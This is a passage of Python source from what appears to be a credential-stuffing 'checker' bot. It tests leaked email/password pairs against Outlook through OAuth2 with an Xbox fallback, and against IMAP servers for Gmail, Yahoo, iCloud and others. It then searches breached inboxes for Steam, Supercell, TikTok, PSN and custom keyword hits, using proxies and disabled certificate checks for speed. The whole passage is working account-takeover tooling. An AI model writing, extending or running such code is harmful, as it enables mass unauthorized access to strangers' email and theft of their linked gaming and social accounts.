        """Try IMAP login for Gmail / Yahoo / custom domains. Returns dict or None."""
        IMAP_SERVERS = {
            'gmail.com': ('imap.gmail.com', 993),
            'googlemail.com': ('imap.gmail.com', 993),
            'yahoo.com': ('imap.mail.yahoo.com', 993),
            'yahoo.co.uk': ('imap.mail.yahoo.com', 993),
            'yahoo.co.in': ('imap.mail.yahoo.com', 993),
            'ymail.com': ('imap.mail.yahoo.com', 993),
            'aol.com': ('imap.aol.com', 993),
            'icloud.com': ('imap.mail.me.com', 993),
            'me.com': ('imap.mail.me.com', 993),
            'mac.com': ('imap.mail.me.com', 993),
            'protonmail.com': ('imap.protonmail.com', 993),
            'proton.me': ('imap.protonmail.com', 993),
            'gmx.com': ('imap.gmx.com', 993),
            'gmx.de': ('imap.gmx.net', 993),
            'web.de': ('imap.web.de', 993),
        }
        try:
            domain = email_addr.split('@')[-1].lower()
            if domain not in IMAP_SERVERS: return None
            host, port = IMAP_SERVERS[domain]
            socket.setdefaulttimeout(timeout)
            imap = imaplib.IMAP4_SSL(host, port)
            imap.login(email_addr, password)
            # Get inbox count
            imap.select('INBOX', readonly=True)
            status, msgs = imap.search(None, 'ALL')
            inbox_count = len(msgs[0].split()) if status == 'OK' and msgs[0] else 0
            # Keyword search
            kw_hits = {}
            if keywords:
                for kw in keywords[:8]:  # limit for speed
                    try:
                        term = f'TEXT "{kw}"' if not '@' in kw else f'FROM "{kw}"'
                        _, found = imap.search(None, term)
                        cnt = len(found[0].split()) if found[0] else 0
                        if cnt > 0: kw_hits[kw] = cnt
                    except: pass
            imap.logout()
            return {'status': 'hit', 'inbox': inbox_count, 'kw_hits': kw_hits, 'domain': domain}
        except imaplib.IMAP4.error:
            return {'status': 'bad'}
        except Exception:
            return None  # timeout / not supported
    # ── STEAM CHECK (hit.py) ───────────────────────────────────────────────
    def check_steam(self, tk, cid):
        try:
            h = {'Authorization': f'Bearer {tk}', 'X-AnchorMailbox': f'CID:{cid}',
                 'Content-Type': 'application/json', 'User-Agent': 'Outlook-Android/2.0'}
            p = {"Cvid": str(uuid.uuid4()), "Scenario": {"Name": "owa.react"},
                 "EntityRequests": [{"EntityType": "Conversation", "ContentSources": ["Exchange"],
                                     "Query": {"QueryString": "noreply@steampowered.com"},
                                     "Size": 10}]}
            r = self.session.post("https://outlook.live.com/search/api/v2/query",
                                  json=p, headers=h, timeout=10, verify=False).json()
            total = int(r['EntitySets'][0]['ResultSets'][0].get('Total', 0))
            return {"count": total}
        except: return {"count": 0}
    # ── SUPERCELL CHECK (hit.py) ───────────────────────────────────────────
    def check_supercell(self, tk, cid):
        try:
            h = {'Authorization': f'Bearer {tk}', 'X-AnchorMailbox': f'CID:{cid}',
                 'Content-Type': 'application/json', 'User-Agent': 'Outlook-Android/2.0'}
            p = {"Cvid": str(uuid.uuid4()), "Scenario": {"Name": "owa.react"},
                 "EntityRequests": [{"EntityType": "Conversation", "ContentSources": ["Exchange"],
                                     "Query": {"QueryString": "supercell.com OR noreply@id.supercell.com"},
                                     "Size": 20}]}
            r = self.session.post("https://outlook.live.com/search/api/v2/query",
                                  json=p, headers=h, timeout=10, verify=False).json()
            rset = r['EntitySets'][0]['ResultSets'][0]
            games = []
            if rset.get('Total', 0) > 0:
                for hit in rset.get('Results', []):
                    text = (hit.get('Subject', '') + ' ' + hit.get('Preview', '')).lower()
                    for g in ['Clash Royale', 'Clash of Clans', 'Brawl Stars', 'Hay Day', 'Boom Beach', 'Squad Busters']:
                        if g.lower() in text and g not in games: games.append(g)
            return games
        except: return []
    # ── TIKTOK CHECK (hit.py) ─────────────────────────────────────────────
    def check_tiktok(self, tk, cid):
        try:
            h = {'Authorization': f'Bearer {tk}', 'X-AnchorMailbox': f'CID:{cid}',
                 'Content-Type': 'application/json', 'User-Agent': 'Outlook-Android/2.0'}
            p = {"Cvid": str(uuid.uuid4()), "Scenario": {"Name": "owa.react"},
                 "EntityRequests": [{"EntityType": "Conversation", "ContentSources": ["Exchange"],
                                     "Query": {"QueryString": "tiktok.com OR account.tiktok"},
                                     "Size": 5}]}
            r = self.session.post("https://outlook.live.com/search/api/v2/query",
                                  json=p, headers=h, timeout=10, verify=False).json()
            rset = r['EntitySets'][0]['ResultSets'][0]
            if rset.get('Total', 0) > 0:
                for hit in rset.get('Results', []):
                    pre = hit.get('Preview', '')
                    m = re.search(r'(?:Hi|Hello|Hey|Dear)\s+([A-Za-z0-9_\.\-]{3,30})', pre)
                    if m: return m.group(1).strip()
        except: pass
        return None
    # ── INBOX SCAN (Optimized: hit.py logic) ──────────────────────────────
    def scan_inbox_enhanced(self, tk, cid, u_kws=None):
        """Enhanced inbox scanning using hit.py logic and target domains"""
        res = {"total": 0, "hits": {}}
        if not tk or not cid: return res
        h = {'Authorization': f'Bearer {tk}', 'X-AnchorMailbox': f'CID:{cid}',
             'User-Agent': 'Outlook-Android/2.0', 'Content-Type': 'application/json'}
        
        # 1. Total Count
        try:
            r_start = self.session.post(
                f"https://outlook.live.com/owa/{quote(cid)}/startupdata.ashx?app=Mini&n=0",
                data="", headers={**h, 'action': 'StartupData', 'x-owa-sessionid': str(uuid.uuid4()), 'content-length': '0'},
                timeout=12, verify=False)
            m_count = re.search(r'"TotalCount"\s*:\s*(\d+)', r_start.text)
            if m_count: res['total'] = int(m_count.group(1))
        except: pass
        # 2. Sequential search for better reliability
        # We check built-in domains in batches for speed, 
        # but check USER keywords individually (hit.py style) for maximum accuracy.
        
        # 2a. Built-in TARGET_DOMAINS
        domains = list(TARGET_DOMAINS.keys())
        for i in range(0, len(domains), 10):
            batch = domains[i:i+10]
            q = ' OR '.join([f'"{k}"' for k in batch])
            payload = {
                "Cvid": str(uuid.uuid4()),
                "Scenario": {"Name": "owa.react"},
                "EntityRequests": [{
                    "EntityType": "Conversation", "ContentSources": ["Exchange"],
                    "Query": {"QueryString": q}, "Size": 50
                }]
            }
            try:
                r = self.session.post("https://outlook.live.com/search/api/v2/query",
                                      json=payload, headers=h, timeout=12, verify=False).json()
                rset = r.get('EntitySets', [{}])[0].get('ResultSets', [{}])[0]
                if rset.get('Total', 0) > 0:
                    for item in rset.get('Results', []):
                        frm = item.get('From', {}).get('EmailAddress', {})
                        sender = (frm.get('Address', '') + ' ' + frm.get('Name', '')).lower()
                        content = (item.get('Subject', '') + ' ' + item.get('Preview', '') + ' ' + sender).lower()
                        for k in batch:
                            if k.lower() in content:
                                name = TARGET_DOMAINS.get(k, k)
                                res['hits'][name] = res['hits'].get(name, 0) + 1
            except: pass
        # 2b. User CUSTOM Keywords (hit.py style - individual search)
        if u_kws:
            for kw in u_kws:
                q = f'"{kw}"'
                if "@" in kw or "." in kw: q = f'from:"{kw}" OR "{kw}"'
                payload = {
                    "Cvid": str(uuid.uuid4()), "Scenario": {"Name": "owa.react"},
                    "EntityRequests": [{"EntityType": "Conversation", "ContentSources": ["Exchange"], "Query": {"QueryString": q}, "Size": 10}]
                }
                try:
                    r = self.session.post("https://outlook.live.com/search/api/v2/query",
                                          json=payload, headers=h, timeout=10, verify=False).json()
                    rset = r.get('EntitySets', [{}])[0].get('ResultSets', [{}])[0]
                    total = rset.get('Total', 0)
                    if total > 0:
                        res['hits'][kw] = res['hits'].get(kw, 0) + total
                except: pass
        return res
    # ── MAIN CHECK ORCHESTRATOR (FAST LOGIN-ONLY for max CPM) ───────────────
    async def check(self, email, password, uk=None, fast=False):
        """Ultra-fast checker: Outlook OAuth2 login → name/country/inbox only.
        No rewards, no subs, no codes, no Minecraft/PSN/Steam — pure speed."""
        if uk is None: uk = []
        loop = asyncio.get_running_loop()
        proxies = dict(self.session.proxies) if self.session.proxies else {}
        def make_checker():
            c = AkazaChecker()
            c.session.verify = False
            if proxies: c.session.proxies = proxies
            return c
        try:
            # ── Single login path: Outlook OAuth2 (hit.py / p7.py method) ──
            out_checker = make_checker()
            outlook_res = await loop.run_in_executor(
                bot_executor, out_checker._outlook_login, email, password)

            if outlook_res == ("2FA", None):
                return {'status': '2fa', 'email': email, 'password': password}
            if outlook_res == ("RETRY", None):
                return {'status': 'proxy_dead', 'email': email, 'password': password}

            outlook_token, cid_out = outlook_res
            outlook_ok = bool(outlook_token and cid_out)

            if not outlook_ok:
                # Fallback: Xbox RPS login to confirm valid/invalid
                up, ppft = await loop.run_in_executor(bot_executor, self.get_sftag_params)
                if not up:
                    return {'status': 'error', 'email': email, 'password': password}
                status, xbox_token = await loop.run_in_executor(
                    bot_executor, self.do_login, email, password, up, ppft)
                if status == 'PROXY_DEAD': return {'status': 'proxy_dead', 'email': email, 'password': password}
                if status == '2FA':        return {'status': '2fa', 'email': email, 'password': password}
                if status == 'BAD':        return {'status': 'bad', 'email': email, 'password': password}
                if status != 'TOKEN':      return {'status': 'bad', 'email': email, 'password': password}
                # Xbox login succeeded but Outlook didn't — still a hit, limited capture
                return {'status': 'hit', 'email': email, 'password': password,
                        'name': 'N/A', 'country': 'N/A',
                        'inbox': {'total': 0, 'hits': {}},
                        'psn': {'count': 0, 'items': []},
                        'steam': {'count': 0}, 'supercell': [], 'tiktok': None,
                        'imap': None}

            # ── Fast parallel captures: name, country, inbox, PSN, Steam, SC, TT ──
            async def safe_run(fn, *args):
                try: return await loop.run_in_executor(bot_executor, fn, *args)
                except: return None

            res = await asyncio.gather(
                safe_run(out_checker.get_profile,          outlook_token, cid_out),   # 0 → (name, country)
                safe_run(out_checker.scan_inbox_enhanced,  outlook_token, cid_out, uk), # 1 → inbox
                safe_run(out_checker.check_psn,            outlook_token, cid_out),   # 2 → psn
                safe_run(out_checker.check_steam,          outlook_token, cid_out),   # 3 → steam
                safe_run(out_checker.check_supercell,      outlook_token, cid_out),   # 4 → supercell
                safe_run(out_checker.check_tiktok,         outlook_token, cid_out),   # 5 → tiktok
                safe_run(AkazaChecker.imap_check, email, password, uk),               # 6 → imap
                return_exceptions=True
            )
            def g(i, default):
                v = res[i]
                return v if not isinstance(v, Exception) and v is not None else default

            nc        = g(0, ('N/A', 'N/A'))
            name, country = nc if isinstance(nc, tuple) else ('N/A', 'N/A')
            inbox     = g(1, {'total': 0, 'hits': {}})
            psn       = g(2, {'count': 0, 'items': [], 'ps_plus': False, 'order_ids': [], 'total_spent': None})
            steam     = g(3, {'count': 0})
            supercell = g(4, [])
            tiktok    = g(5, None)
            imap_res  = g(6, None)

            return {'status': 'hit', 'email': email, 'password': password,
                    'name': name, 'country': country,
                    'inbox': inbox, 'psn': psn, 'steam': steam,
                    'supercell': supercell, 'tiktok': tiktok, 'imap': imap_res}
        except Exception as e:
            logger.exception(f"Check error for {email}: {e}")
            return {'status': 'error', 'email': email, 'password': password}
